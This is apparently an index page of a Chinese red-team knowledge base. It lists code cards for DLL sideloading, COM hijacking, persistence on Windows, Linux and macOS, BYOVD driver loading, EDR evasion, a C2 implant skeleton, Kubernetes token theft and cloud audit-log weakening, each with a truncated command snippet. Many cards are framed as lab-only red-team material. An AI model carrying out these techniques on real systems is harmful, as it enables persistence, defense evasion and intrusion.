| R-C2X-229 | DLL 导出转发器自动生成器<br>[sideload/导出转发器生成.md](sideload/导出转发器生成.md) | 解析 dumpbin /exports <ORIG_DLL> 输出或直接读 PE 导出目录（ImageDirectoryEntryToData… | 见卡内前提 | 已交付 |
| R-C2X-230 | COM TreatAs 类重定向劫持<br>[com/TreatAs类重定向劫持.md](com/TreatAs类重定向劫持.md) | RegCreateKeyExW(HKCU, "Software\Classes\CLSID\{<TARGET_CLSID>}\TreatAs")… | 见卡内前提 | 已交付 |
| R-C2X-227 | 清单与激活上下文 DLL 重定向<br>[sideload/清单激活上下文重定向.md](sideload/清单激活上下文重定向.md) | 自备宿主清单 <HOST_EXE>.manifest 写 <dependency><dependentAssembly><assemblyIde… | 见卡内前提 | 已交付 |
| R-C2X-231 | 计划任务 COM 类覆盖劫持<br>[com/计划任务类COM覆盖.md](com/计划任务类COM覆盖.md) | 先备份 reg export "HKCU\Software\Classes\CLSID\{0F87369F-A4E5-4CFC-BD3E-73E… | 见卡内前提 | 已交付 |
| R-C2X-232 | Shell 扩展处理程序劫持<br>[com/Shell扩展处理程序劫持.md](com/Shell扩展处理程序劫持.md) | 注册 HKCU\Software\Classes\*\shellex\ContextMenuHandlers\<HANDLER_NAME> 默认… | 见卡内前提 | 已交付 |
| R-C2X-233 | WMI 事件订阅持久化<br>[persist/WMI事件订阅持久化.md](persist/WMI事件订阅持久化.md) | 管理员 PowerShell 在 root/subscription 依次 Set-WmiInstance -Class __EventFilt… | 见卡内前提 | 已交付 |
| R-C2X-234 | Run 键与启动文件夹启动链<br>[persist/Run键与启动文件夹.md](persist/Run键与启动文件夹.md) | RegSetValueExW(HKCU, "Software\Microsoft\Windows\CurrentVersion\Run", <V… | 见卡内前提 | 已交付 |
| R-C2X-235 | IFEO Debugger 劫持<br>[persist/IFEO调试器劫持.md](persist/IFEO调试器劫持.md) | 仅在自备隔离测试机先备份 reg export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersi… | 见卡内前提 | 已交付 |
| R-C2X-236 | Winlogon Shell 与 Userinit 劫持<br>[persist/Winlogon启动项修改.md](persist/Winlogon启动项修改.md) | 仅自备隔离测试机（先打快照）：reg export "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVer… | 见卡内前提 | 已交付 |
| R-C2X-237 | 计划任务 COM 接口创建<br>[persist/计划任务COM接口注册.md](persist/计划任务COM接口注册.md) | CoInitializeEx → CoCreateInstance(CLSIDFromString(L"{0F87369F-A4E5-4CFC-… | 见卡内前提 | 已交付 |
| R-C2X-238 | 服务创建与自启动宿主组合<br>[persist/服务创建与自启动宿主.md](persist/服务创建与自启动宿主.md) | 管理员 OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE) → CreateServic… | 见卡内前提 | 已交付 |
| R-C2X-239 | BITS 任务通知命令持久化<br>[persist/BITS任务通知命令.md](persist/BITS任务通知命令.md) | 普通用户 CoInitializeEx → CoCreateInstance(CLSID_BackgroundCopyManager, IID_… | 见卡内前提 | 已交付 |
| R-C2X-240 | 打印处理器与监视器 DLL 白利用<br>[persist/打印处理器与监视器DLL.md](persist/打印处理器与监视器DLL.md) | 仅隔离测试机管理员：reg export "HKLM\SYSTEM\CurrentControlSet\Control\Print" <BACK… | 见卡内前提 | 已交付 |
| R-C2X-241 | AppInit_DLLs 与 AppCertDlls 测试卡<br>[persist/AppInit与AppCert测试.md](persist/AppInit与AppCert测试.md) | 仅旧系统或无安全启动的隔离测试机，先 reg export 备份：RegSetValueExW(HKLM, "SOFTWARE\Microsof… | 见卡内前提 | 已交付 |
| R-C2X-242 | 白加黑宿主选择核对脚本<br>[verify/宿主选择核对脚本.md](verify/宿主选择核对脚本.md) | 只读 PowerShell 脚本：在 <CANDIDATE_DIR> 枚举 *.exe → Get-AuthenticodeSignature… | 见卡内前提 | 已交付 |
| R-C2X-243 | 侧加载触发验证脚本<br>[verify/侧加载触发验证.md](verify/侧加载触发验证.md) | 管理员 PowerShell：$t0=Get-Date → Start-Process -FilePath <HOST_EXE> -Workin… | 见卡内前提 | 已交付 |
| R-C2X-244 | 批量签名校验脚本<br>[verify/批量签名校验.md](verify/批量签名校验.md) | 递归枚举 <SCAN_DIR> 下 .exe/.dll/.sys/.ps1/.msi → 对每个文件 Get-AuthenticodeSigna… | 见卡内前提 | 已交付 |
| R-C2X-245 | 自签测试 CA 链与测试签名策略配置<br>[verify/自签测试CA链配置.md](verify/自签测试CA链配置.md) | 在离线测试机生成自建根 CA：New-SelfSignedCertificate -Type Custom -Subject "CN=<TEST… | 见卡内前提 | 已交付 |
| R-C2X-246 | 白加黑投递包构建脚本<br>[pack/投递包构建脚本.md](pack/投递包构建脚本.md) | 目录布局 <PACK_NAME>/host/ 放自备 <HOST_EXE>、<DLL_NAME>、可选 <CONFIG_NAME> 与 READ… | 见卡内前提 | 已交付 |
| R-C2X-247 | 白加黑演示环境清理与回滚脚本<br>[verify/演示环境清理回滚.md](verify/演示环境清理回滚.md) | 幂等 PowerShell 脚本按 <CLEANUP_MANIFEST>（JSON 白名单，只列本演示创建的对象）逐项处理：① 服务：存在则 S… | 见卡内前提 | 已交付 |
| R-C2X-248 | 自备测试驱动加载器<br>[自备测试驱动加载器.md](自备测试驱动加载器.md) | OpenSCManagerW(SC_MANAGER_CREATE_SERVICE) → CreateServiceW(SERVICE_KERNE… | 见卡内前提 | 已交付 |
| R-C2X-249 | 内核进程/线程通知回调注册与注销<br>[内核进程线程通知回调.md](内核进程线程通知回调.md) | DriverEntry → PsSetCreateProcessNotifyRoutineEx(NotifyCreateProcess, FAL… | 见卡内前提 | 已交付 |
| R-C2X-250 | Minifilter 文件回调骨架<br>[Minifilter文件回调骨架.md](Minifilter文件回调骨架.md) | DriverEntry → FltRegisterFilter(DriverObject, &Registration, &FilterHand… | 见卡内前提 | 已交付 |
| R-C2X-251 | BYOVD 服务加载与 IOCTL 调用骨架<br>[BYOVD服务加载与IOCTL调用.md](BYOVD服务加载与IOCTL调用.md) | OpenSCManagerW → CreateServiceW(SERVICE_KERNEL_DRIVER、lpBinaryPathName=<… | 见卡内前提 | 已交付 |
| R-C2X-252 | 进程挂起/冻结类验证<br>[进程挂起与恢复验证.md](进程挂起与恢复验证.md) | OpenProcess(PROCESS_SUSPEND_RESUME, FALSE, <TARGET_PID>) → NtSuspendProc… | 见卡内前提 | 已交付 |
| R-C2X-253 | 句柄复制与进程访问验证<br>[句柄复制与进程访问验证.md](句柄复制与进程访问验证.md) | 自备进程 A 打开 <OBJECT_NAME>（事件、文件或进程句柄）→ DuplicateHandle(GetCurrentProcess()… | 见卡内前提 | 已交付 |
| R-C2X-254 | EDR 用户态模块与钩子清单采集<br>[EDR模块与钩子清单采集.md](EDR模块与钩子清单采集.md) | CreateToolhelp32Snapshot(TH32CS_SNAPMODULE, <TARGET_PID>) → Module32Firs… | 见卡内前提 | 已交付 |
| R-C2X-255 | 内核通知移除后的遥测断档验证<br>[内核通知移除遥测断档验证.md](内核通知移除遥测断档验证.md) | 自备教学驱动注册 PsSetCreateProcessNotifyRoutineEx 与 PsSetCreateLoadImageNotifyR… | 见卡内前提 | 已交付 |
| R-C2X-256 | 驱动完整性与缓解状态检测脚本<br>[驱动完整性与缓解状态判读.md](驱动完整性与缓解状态判读.md) | 只读脚本：Confirm-SecureBootUEFI、Get-CimInstance -Namespace root\Microsoft\Wi… | 见卡内前提 | 已交付 |
| R-C2X-257 | PatchGuard/驱动兼容性探测<br>[PatchGuard与驱动兼容性探测.md](PatchGuard与驱动兼容性探测.md) | 只读判读流程：动态取 ntdll!RtlGetVersion（不用已弃用的 GetVersionEx）取得 dwMajorVersion/dwM… | 见卡内前提 | 已交付 |
| R-C2X-258 | 硬件断点 Hook 组合验证<br>[硬件断点Hook组合验证.md](硬件断点Hook组合验证.md) | 与 R-C2X-204 的 API 转发/恢复区分，本卡专注调试寄存器路径：在自备测试进程 <TARGET_PID> 的目标 API <TARG… | 见卡内前提 | 已交付 |
| R-C2X-259 | EDR 进程/服务/驱动状态只读采集脚本<br>[EDR进程服务驱动状态采集.md](EDR进程服务驱动状态采集.md) | 只读采集：Get-CimInstance Win32_Service 按 <VENDOR_PATTERN> 过滤名称、DisplayName、P… | 见卡内前提 | 已交付 |
| R-C2X-260 | 端点对抗检测映射与边界说明<br>[端点对抗检测映射与边界说明.md](端点对抗检测映射与边界说明.md) | 检查脚本与映射配置（非攻击实现）：<MAPPING_FILE>（YAML/JSON）定义 card_id → telemetry_source（… | 见卡内前提 | 已交付 |
| R-C2X-261 | 内核驱动实验清理与恢复脚本<br>[内核驱动实验清理与恢复.md](内核驱动实验清理与恢复.md) | 恢复顺序脚本：fltmc unload <FILTER_NAME>（Minifilter 实验）→ sc.exe stop <SERVICE_N… | 见卡内前提 | 已交付 |
| R-C2X-262 | Linux memfd_create 无文件加载<br>[memfd_create无文件加载.md](memfd_create无文件加载.md) | int fd = memfd_create("<MEMFD_NAME>", MFD_CLOEXEC)，失败回退 syscall(SYS_memf… | 见卡内前提 | 已交付 |
| R-C2X-263 | Linux ld.so.preload 与 LD_PRELOAD 用户态劫持<br>[ld.so.preload与LD_PRELOAD劫持.md](ld.so.preload与LD_PRELOAD劫持.md) | 自备 libhook.so：__attribute__((constructor)) 初始化，覆盖 open/read/write 等符号并在函… | 见卡内前提 | 已交付 |
| R-C2X-264 | Linux .init_array 构造器注入与 ELF 修补<br>[ELF构造器注入与修补.md](ELF构造器注入与修补.md) | 变体 A：自备 ctor.c 用 __attribute__((constructor)) 生成 <VICTIM_ELF>，运行观察构造器在 m… | 见卡内前提 | 已交付 |
| R-C2X-265 | Linux systemd 服务与定时器持久化<br>[systemd服务与定时器持久化.md](systemd服务与定时器持久化.md) | 写单元文件 <UNIT_NAME>.service：[Unit] Description=<DESC>、[Service] Type=onesh… | 见卡内前提 | 已交付 |
| R-C2X-266 | Linux cron/at 与 shell 启动脚本持久化<br>[cron与启动脚本持久化.md](cron与启动脚本持久化.md) | 备份 crontab -l > <CRONTAB_BACKUP>（无 crontab 时记录为空标记），写入实验任务 * * * * * <TE… | 见卡内前提 | 已交付 |
| R-C2X-268 | macOS DYLD_INSERT_LIBRARIES 与 dylib 劫持<br>[DYLD注入与dylib劫持.md](DYLD注入与dylib劫持.md) | 自备 evil.dylib：clang -dynamiclib -o <DYLIB_NAME> evil.c -framework Founda… | 见卡内前提 | 已交付 |
| R-C2X-269 | macOS launchd LaunchAgent/LaunchDaemon 持久化<br>[launchd持久化配置与清理.md](launchd持久化配置与清理.md) | 写 plist <PLIST_PATH>（~/Library/LaunchAgents/<LABEL>.plist 或 /Library/Lau… | 见卡内前提 | 已交付 |
| R-C2X-270 | macOS Mach-O 内存加载器<br>[MachO内存加载器.md](MachO内存加载器.md) | 自备测试载荷：clang -c -fPIC payload.c 后用 objcopy/xxd -i 转字节数组，或 nasm 汇编函数 → mm… | 见卡内前提 | 已交付 |
| R-C2X-267 | Linux auditd/eBPF 遥测限制验证<br>[Linux审计与eBPF遥测限制验证.md](Linux审计与eBPF遥测限制验证.md) | 仅授权测试机：先 cp -a /etc/audit /etc/audit/auditd.conf <AUDIT_BACKUP>、auditctl… | 见卡内前提 | 已交付 |
| R-C2X-271 | macOS quarantine 与 TCC 状态只读检查脚本<br>[quarantine与TCC状态检查.md](quarantine与TCC状态检查.md) | 只读脚本：xattr -l <TARGET_APP> 读取 com.apple.quarantine（flag;timestamp;agent… | 见卡内前提 | 已交付 |
| R-C2X-273 | 云审计日志弱化验证<br>[云审计日志弱化验证.md](云审计日志弱化验证.md) | 仅授权测试账号：操作前导出基线配置 aws --profile <AWS_PROFILE> --region <REGION> cloudtra… | 见卡内前提 | 已交付 |
| R-C2X-274 | 跨平台 C2 植入体骨架<br>[跨平台C2植入体骨架.md](跨平台C2植入体骨架.md) | Go 1.22+ 单文件骨架：配置经 -ldflags "-X main.c2Host=<C2_HOST> -X main.c2Port=<C2… | 见卡内前提 | 已交付 |
| R-C2X-275 | 跨平台实验清理与证据快照脚本<br>[跨平台实验清理与证据快照.md](跨平台实验清理与证据快照.md) | 先证据后清理：按 <EXPERIMENT_TAG> 收集本批实验产物（Linux 配置备份与日志、macOS plist 与日志、Windows… | 见卡内前提 | 已交付 |
| R-C2X-272 | Kubernetes Pod 内 C2 回连与投影令牌读取<br>[Pod回连与令牌读取.md](Pod回连与令牌读取.md) | 自建 kind/k3d/minikube 靶场：kubectl create namespace <NS>、kubectl create ser… | 见卡内前提 | 已交付 |

## 待补齐范围补充交付

以下材料对应 [RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md)「待补齐范围与后续演化」中「重定向器与钓鱼基础设施生命周期」与「Defense Impairment 端点对抗」两行，手写交付、不占用 R-C2X 编号，不计入上方 237 张计划卡计数：

- [redirector/重定向器生命周期与域名证书分类.md](redirector/重定向器生命周期与域名证书分类.md)：重定向器上线到退役的十状态机、自建测试域名与证书分类清单、隔离靶场预热五维度与多节点容量/失败切换验证步骤（非代码卡说明文档）。
- [redirector/健康检查与失败切换脚本.md](redirector/健康检查与失败切换脚本.md)：nginx/HAProxy 健康检查模板与 Python 主动探测、自动摘挂后端与回滚脚本，与 [redirector/nginx与iptables规则.md](redirector/nginx与iptables规则.md) 互链。
- [EDR进程冻结与恢复验证.md](EDR进程冻结与恢复验证.md)：仅针对自备模拟 EDR 服务 `cskf-lab-mock-edr`，对比 `NtSuspendProcess` 挂起与 SCM 服务停止两类冻结的心跳断档、探针延迟补抓/永久漏报与恢复连续性。
- [内核回调脱钩与遥测断档验证.md](内核回调脱钩与遥测断档验证.md)：自备 WDM 驱动通过受控 IOCTL 门控抑制/注销/重注册进程与线程通知回调（拒绝手工篡改内核回调指针表），对照外部活动真值量化遥测断档，含与 R-C2X-249/252/255 的分工去重说明。

## 维护约定

- 新卡交付时，在 [RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md) 对应行把认领状态改为 `已交付` 并更新目标文件链接；同时在本页对应子目录表中把计划路径改为相对链接、状态改为 `已交付`，核对编号区间与总数。
- 公共导航、跨主题入口和新增子目录由维护者合并；不建 JSON 索引、全局编号表或版本路径表。

## 来源与许可

本页基于 [RED-C2X-HANDOFF.md](../../../../RED-C2X-HANDOFF.md) 的代码卡规划整理；原创部分采用 MIT 许可，取得日期 2026-12-22。

<!-- kb-navigation:start -->

- [AMSI/](AMSI/README.md)
- [ETW/](ETW/README.md)
- [beacon/](beacon/README.md)
- [caldera/](caldera/README.md)
- [channel/](channel/README.md)
- [cloud/](cloud/README.md)
- [com/](com/README.md)
- [dotnet/](dotnet/README.md)
- [framework/](framework/README.md)
- [handle/](handle/README.md)
- [hook/](hook/README.md)
- [implant/](implant/README.md)
- [memory/](memory/README.md)
- [multi/](multi/README.md)
- [pack/](pack/README.md)
- [pe/](pe/README.md)
- [persist/](persist/README.md)
- [profile/](profile/README.md)
- [redirector/](redirector/README.md)
- [scripts/](scripts/README.md)
- [server/](server/README.md)
- [sideload/](sideload/README.md)
- [sleep/](sleep/README.md)
- [sliver/](sliver/README.md)
- [spoof/](spoof/README.md)
- [syscall/](syscall/README.md)
- [transport/](transport/README.md)
- [verify/](verify/README.md)
- [代理链/](代理链/README.md)
- [重定向器/](重定向器/README.md)
- [隧道/](隧道/README.md)
- [Atom表注入.md](Atom表注入.md)
- [BYOVD服务加载与IOCTL调用.md](BYOVD服务加载与IOCTL调用.md)
- [DYLD注入与dylib劫持.md](DYLD注入与dylib劫持.md)
- [EDR模块与钩子清单采集.md](EDR模块与钩子清单采集.md)
- [EDR进程冻结与恢复验证.md](EDR进程冻结与恢复验证.md)
- [EDR进程服务驱动状态采集.md](EDR进程服务驱动状态采集.md)
- [ELF构造器注入与修补.md](ELF构造器注入与修补.md)
- [InstrumentationCallback执行劫持.md](InstrumentationCallback执行劫持.md)
- [LdrLoadDll反射调用注入.md](LdrLoadDll反射调用注入.md)
- [Linux审计与eBPF遥测限制验证.md](Linux审计与eBPF遥测限制验证.md)
- [MachO内存加载器.md](MachO内存加载器.md)
- [Minifilter文件回调骨架.md](Minifilter文件回调骨架.md)
- [NtContinue上下文恢复注入.md](NtContinue上下文恢复注入.md)
- [PatchGuard与驱动兼容性探测.md](PatchGuard与驱动兼容性探测.md)
- [Pod回连与令牌读取.md](Pod回连与令牌读取.md)
- [WOW64跨架构注入.md](WOW64跨架构注入.md)
- [cron与启动脚本持久化.md](cron与启动脚本持久化.md)
- [launchd持久化配置与清理.md](launchd持久化配置与清理.md)
- [ld.so.preload与LD_PRELOAD劫持.md](ld.so.preload与LD_PRELOAD劫持.md)
- [memfd_create无文件加载.md](memfd_create无文件加载.md)
- [quarantine与TCC状态检查.md](quarantine与TCC状态检查.md)
- [systemd服务与定时器持久化.md](systemd服务与定时器持久化.md)
- [事务镂空注入.md](事务镂空注入.md)
- [云审计日志弱化验证.md](云审计日志弱化验证.md)
- [入口点覆写注入.md](入口点覆写注入.md)
- [全局钩子注入.md](全局钩子注入.md)
- [内核回调脱钩与遥测断档验证.md](内核回调脱钩与遥测断档验证.md)
- [内核进程线程通知回调.md](内核进程线程通知回调.md)
- [内核通知移除遥测断档验证.md](内核通知移除遥测断档验证.md)
- [内核驱动实验清理与恢复.md](内核驱动实验清理与恢复.md)
- [协议与帧格式约定.md](协议与帧格式约定.md)
- [句柄复制与进程访问验证.md](句柄复制与进程访问验证.md)
- [回调函数注入.md](回调函数注入.md)
- [异常处理执行链注入.md](异常处理执行链注入.md)
- [术语表.md](术语表.md)
- [模块镂空与PhantomDLL.md](模块镂空与PhantomDLL.md)
- [注入清理与回滚.md](注入清理与回滚.md)
- [注入目标探测与安全选择.md](注入目标探测与安全选择.md)
- [注入验证靶进程与观测脚本.md](注入验证靶进程与观测脚本.md)
- [特殊用户APC注入.md](特殊用户APC注入.md)
- [硬件断点Hook组合验证.md](硬件断点Hook组合验证.md)
- [窗口过程替换注入.md](窗口过程替换注入.md)
- [端点对抗检测映射与边界说明.md](端点对抗检测映射与边界说明.md)
- [线程执行劫持.md](线程执行劫持.md)
- [自备测试驱动加载器.md](自备测试驱动加载器.md)
- [节映射注入增强.md](节映射注入增强.md)
- [跨平台C2植入体骨架.md](跨平台C2植入体骨架.md)
- [跨平台实验清理与证据快照.md](跨平台实验清理与证据快照.md)
- [跨进程注入权限准备.md](跨进程注入权限准备.md)
- [进程挂起与恢复验证.md](进程挂起与恢复验证.md)
- [间接系统调用与栈伪造注入.md](间接系统调用与栈伪造注入.md)
- [驱动完整性与缓解状态判读.md](驱动完整性与缓解状态判读.md)

<!-- kb-navigation:end -->
